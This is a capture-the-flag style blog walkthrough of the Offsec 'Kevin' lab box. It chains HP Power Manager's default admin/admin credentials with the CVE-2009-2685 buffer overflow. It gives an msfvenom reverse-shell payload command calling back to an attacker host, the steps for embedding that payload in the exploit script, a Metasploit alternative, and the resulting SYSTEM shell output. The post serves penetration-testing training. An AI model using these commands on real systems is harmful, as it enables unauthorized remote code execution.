---
layout: post
title: "Offsec Proving Grounds - Kevin Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-11-25
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows, cve]
img: ":2025-11-25-kevin/Pasted-image-20251125164631.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Kevin — Proving Grounds

**IP:** 192.168.199.45
**OS:** Windows 7 Ultimate N (x86)
**Stack:** GoAhead WebServer / HP Power Manager 4.2
**Vulnerability chain:** Default credentials → CVE-2009-2685 buffer overflow → NT AUTHORITY\SYSTEM

---

## 1. Overview

Kevin is a Windows 7 box running HP Power Manager — an older UPS management application exposed on port 80. The path in is two steps: default credentials give you authenticated access, and from there a known buffer overflow in the log export endpoint delivers a SYSTEM shell without any privilege escalation required. This box is a clean example of why legacy software on internal networks is dangerous even without network-level exposure — the vulnerability is from 2009 and still works.

---

## 2. Reconnaissance

### 2.1 Port Scan

I ran a full TCP scan with service and script detection:

```bash
nmap -Pn -p- -O -sV -sS -sC -A 192.168.199.45
```

| Port | State | Service | Version |
|------|-------|---------|---------|
| 80 | open | http | GoAhead WebServer |
| 135 | open | msrpc | Microsoft Windows RPC |
| 139 | open | netbios-ssn | Windows netbios |
| 445 | open | microsoft-ds | Windows 7 Ultimate N 7600 |
| 3389 | open | ms-wbt-server | Microsoft Terminal Service |
| 3573 | open | tag-ups-1? | — |

The `tag-ups-1` service on 3573 is a UPS management protocol — together with the HTTP title of "HP Power Manager" on port 80, this immediately told me what I was dealing with. SMB signing was disabled on 445, and the OS banner confirmed Windows 7 (6.1.7600) — no patches applied.

### 2.2 Web Enumeration

Navigating to port 80 redirected me to `/index.asp`, landing on the HP Power Manager login page. I searched for the default credentials for this software and found that HP ships it with `admin` / `admin`. I tried those and got straight in.

![:img](:2025-11-25-kevin/Pasted-image-20251125170952.png)

After logging in I checked the Help page in the main menu and confirmed the installed version:

**HP Power Manager 4.2 (Build 7)**

![:img](:2025-11-25-kevin/Pasted-image-20251125171201.png)

---

## 3. Vulnerability Identification

With the version confirmed, I searched for known exploits:

```bash
searchsploit "HP Power Manager"
```

This returned EDB-10099 — a remote buffer overflow in the `formExportDataLogs` endpoint, affecting HP Power Manager 4.2. The CVE is **CVE-2009-2685**.

The vulnerability is in the `fileName` POST parameter sent to `/goform/formExportDataLogs`. The application fails to validate the length of the input, allowing an attacker to overflow the stack buffer and redirect execution. The exploit uses an egg hunter (`b33fb33f`) placed in the overflow buffer to locate the actual shellcode, which is embedded in the HTTP `Accept:` header — a two-stage delivery that works around the limited buffer size at the overflow point.

A Python 3 port of the original exploit is available at [CountablyInfinite/HP-Power-Manager-Buffer-Overflow-Python3](https://github.com/CountablyInfinite/HP-Power-Manager-Buffer-Overflow-Python3/blob/master/hp_pm_exploit_p3.py). The script handles the full exploit chain and spawns its own `nc` listener internally — no separate terminal needed.

---

## 4. Exploitation

### Step 1 — Generate custom shellcode

The exploit script's `buf` variable needs to be replaced with a fresh reverse shell payload. Several characters are bad and will corrupt the overflow, so they must be excluded. I used `x86/alpha_mixed` initially but it failed with a permutation error; `call4_dword_xor` was used automatically as the fallback encoder.

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.45.245 LPORT=8000 \
  EXITFUNC=thread \
  -b '\x00\x1a\x3a\x26\x3f\x25\x23\x20\x0a\x0d\x2f\x2b\x0b\x05' \
  -e x86/alpha_mixed --platform windows -f python -o shell3.txt
```

Final payload size: 348 bytes.

> Full bad char reference from the walkthrough (superset): `\x00\x3a\x26\x3f\x25\x23\x20\x0a\x0d\x2f\x2b\x0b\x5c\x3d\x3b\x2d\x2c\x2e\x24\x25\x1a`

**Why it works:** The `Accept:` header has a much larger buffer than the overflow point at `fileName`. The egg hunter — a small stub that scans process memory for the `b33fb33f` tag — runs first in the overflow, finds the shellcode in the header, and jumps to it. This sidesteps the tight size constraints at the actual vulnerable parameter.

### Step 2 — Embed shellcode in the exploit script

I opened `hp_pm_exploit_p3.py` and found the `buf` variable block — the lines starting with `buf = egg` followed by `buf += "\x..."` lines. I replaced the entire `buf +=` block with the msfvenom output from `shell3.txt`, keeping the egg intact at the top:

```python
egg = "b33fb33f"
buf = egg
buf += "\x..."   # paste msfvenom -f python output here
buf += "\x..."
# ...
```

The `egg = "b33fb33f"` line and `buf = egg` must stay — the egg hunter in the overflow is looking for that specific 8-byte marker.

The script also contains a `system("nc -nlvp " + str(LPORT))` call at the bottom, meaning it launches its own listener on the LPORT argument. No separate netcat terminal is required.

### Step 3 — Execute the buffer overflow

```bash
python hp_pm_exploit_p3.py 192.168.199.45 80 8000
```

```
[+] HP Power Manager 'formExportDataLogs' Buffer Overflow Exploit
[+] Sending exploit to Ip 192.168.199.45 on port 80. Starting local listener on port 8000
listening on [any] 8000 ...
connect to [192.168.45.245] from (UNKNOWN) [192.168.199.45] 49181
Microsoft Windows [Version 6.1.7600]

C:\Windows\system32>
```

The shell landed at `C:\Windows\system32>`. Running `whoami` confirmed `nt authority\system` — the HP Power Manager service runs as SYSTEM, so the reverse shell inherits those privileges directly. No privilege escalation step required.

![:img](:2025-11-25-kevin/Pasted-image-20251125180712.png)

---

### Alternative — Metasploit module

A Metasploit module also covers this vulnerability:

```bash
msfconsole
use exploit/windows/http/hp_power_manager_filename
set RHOST 192.168.199.45
set LHOST 192.168.45.245
set LPORT 443
run
```

If the module completes with no session opened, re-run it — this is a known intermittent issue with this module and a second attempt consistently succeeds.

---

## 5. Proof

```powershell
hostname; whoami; type C:\Users\Administrator\Desktop\proof.txt; ipconfig
```

```
kevin
nt authority\system
89fd9f2d2b1f71428f40788392275e5f
```

![:img](:2025-11-25-kevin/Pasted-image-20251125180914.png)

---

## 6. What I Learned

**What worked:**
- Default credential lookup before trying any brute force — `admin`/`admin` got me in immediately and revealed the exact software version
- The CountablyInfinite Python 3 port of EDB-10099 worked cleanly once the shellcode was swapped in; the egg hunter delivery via the `Accept:` header is elegant and worth understanding

**What I got stuck on:**
- `x86/alpha_mixed` failed with a "no permutation found" error when called without specifying the encoder architecture explicitly; `call4_dword_xor` kicked in automatically and the payload still worked, but understanding why alpha_mixed failed here is worth revisiting
- The bad char list in the walkthrough is longer than what I actually needed — the operative working list ended up being a subset; documenting both as a reference

**Key takeaway:**
Services like HP Power Manager often run as SYSTEM because they need to manage hardware-level resources. That design choice means any RCE vulnerability in the application skips straight to the highest privilege level on the machine. When you see UPS management software, power monitoring agents, or backup utilities in a scan — check for default creds and old CVEs before anything else.

---

## 7. References

- EDB-10099: [https://www.exploit-db.com/exploits/10099](https://www.exploit-db.com/exploits/10099)
- CVE-2009-2685: HP Power Manager `formExportDataLogs` Remote Buffer Overflow
- Python 3 port: [https://github.com/CountablyInfinite/HP-Power-Manager-Buffer-Overflow-Python3](https://github.com/CountablyInfinite/HP-Power-Manager-Buffer-Overflow-Python3)
- Metasploit module: `exploit/windows/http/hp_power_manager_filename`
